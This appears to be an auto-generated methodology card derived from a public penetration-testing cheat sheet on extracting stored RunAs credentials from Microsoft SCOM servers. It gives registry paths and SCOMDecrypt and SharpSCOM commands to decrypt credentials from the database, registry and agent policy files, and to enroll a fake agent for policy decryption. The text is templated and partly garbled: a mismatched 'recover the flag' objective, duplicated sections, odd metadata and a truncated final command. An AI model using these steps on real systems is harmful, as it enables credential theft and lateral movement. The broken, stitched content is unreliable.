# Deployment - SCOM

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-34B5C4A66B306FD0`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/deployment-scom.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/deployment-scom.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

breakfix/SharpSCOM - A C# utility for interacting with SCOM. nccgroup/SCOMDecrypt - SCOMDecrypt is a tool to decrypt stored RunAs credentials from SCOM servers.

## Concept

breakfix/SharpSCOM - A C# utility for interacting with SCOM. nccgroup/SCOMDecrypt - SCOMDecrypt is a tool to decrypt stored RunAs credentials from SCOM servers.

## Objective

Reproduce the documented solution for Deployment - SCOM and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Recovery from SCOM database
- Recovery from SCOM database (command 2)
- Recovery via Registry
- Recovery via Policy File

## Tools

file

## Phases

### exploitation: Recovery from SCOM database

The location of the SCOM database containing the RunAs credentials can be found by querying the following registry keys: Decrypt the stored credentials stored inside the SCOM management server database:

```bash
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\System Center\2010\Common\Database\DatabaseServerName
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\System Center\2010\Common\Database\DatabaseName
```

### exploitation: Recovery from SCOM database (command 2)

The location of the SCOM database containing the RunAs credentials can be found by querying the following registry keys: Decrypt the stored credentials stored inside the SCOM management server database:

```bash
.\SCOMDecrypt.exe
powershell-import C:\path\to\SCOMDecrypt.ps1
powershell Invoke-SCOMDecrypt
```

### exploitation: Recovery via Registry

Stored at HKLM\SYSTEM\CurrentControlSet\Services\HealthService\Parameters\Management Groups\$MANAGEMENT_GROUP$\SSDB\SSIDs\.

```bash
.\SharpSCOM.exe DecryptRunAs
```

### exploitation: Recovery via Policy File

Use DPAPI to decrypt the RunAs credential from the policy.

```bash
cat C:\Program Files\Microsoft Monitoring Agent\Agent\Health Service State\Connector Configuration Cache\$MANAGEMENT_GROUP_NAME$\OpsMgrConnector.Config
SharpSCOM DecryptPolicy /data:
```

### exploitation: Recovery after enrolling a new agent

Requirements: Management group name: HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\HealthService\Parameters\Management Groups\*

```bash
SharpSCOM.exe autoenroll /managementgroup:SCOM1 /server:scom.domain.lab /hostname:fake1.domain.lab /outfile:C:\Users\admin\desktop\policy_new.xml

# After enrolling a new agent, the attacker can decrypt the policy
SharpSCOM.exe decryptpolicy /data:"DAEAAA /key:
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/deployment-scom.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/deployment-scom.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
